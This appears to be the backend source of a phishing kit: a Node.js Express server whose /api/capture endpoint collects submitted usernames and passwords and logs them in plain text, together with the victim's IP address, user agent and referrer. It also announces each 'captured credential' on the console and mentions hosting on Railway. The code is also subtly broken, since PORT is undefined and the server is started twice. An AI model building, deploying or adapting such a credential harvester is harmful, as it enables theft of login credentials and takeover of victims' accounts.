const express = require('express');
const fs = require('fs');
const path = require('path');

const app = express();
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
});

// Middleware to parse JSON and URL-encoded data
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Serve static files from the 'public' folder
app.use(express.static(path.join(__dirname, 'public')));

// Define the log file path
const LOG_FILE = path.join(__dirname, 'captured_credentials.log');

// API Endpoint to capture credentials
app.post('/api/capture', (req, res) => {
    const { username, password } = req.body;
    
    // Get IP address (Express automatically parses X-Forwarded-For if behind a proxy like Railway)
    const ip = req.ip;
    
    // Get User Agent (Browser/OS info)
    const userAgent = req.get('User-Agent');
    
    // Timestamp
    const timestamp = new Date().toISOString();

    // Format the log entry
    const logEntry = `
--------------------------------------------------
[TIMESTAMP] ${timestamp}
[IP ADDRESS] ${ip}
[USERNAME]   ${username}
[PASSWORD]   ${password}
[USER AGENT] ${userAgent}
[REFERRER]   ${req.headers.referer || 'None'}
--------------------------------------------------
`;

    // Append to file
    fs.appendFile(LOG_FILE, logEntry, (err) => {
        if (err) {
            console.error('Error writing to log file:', err);
            return res.status(500).json({ status: 'error', message: 'Failed to log' });
        }
        
        // Log to Railway console as well
        console.log(`\n🚨 NEW CREDENTIAL CAPTURED:\nUser: ${username}\nPass: ${password}\nIP: ${ip}\n`);

        // Return success to frontend
        res.json({ status: 'success', message: 'Credentials received' });
    });
});

// Start server
app.listen(PORT, () => {
    console.log(`✅ Server running on port ${PORT}`);
    console.log(`📂 Log file location: ${LOG_FILE}`);
});
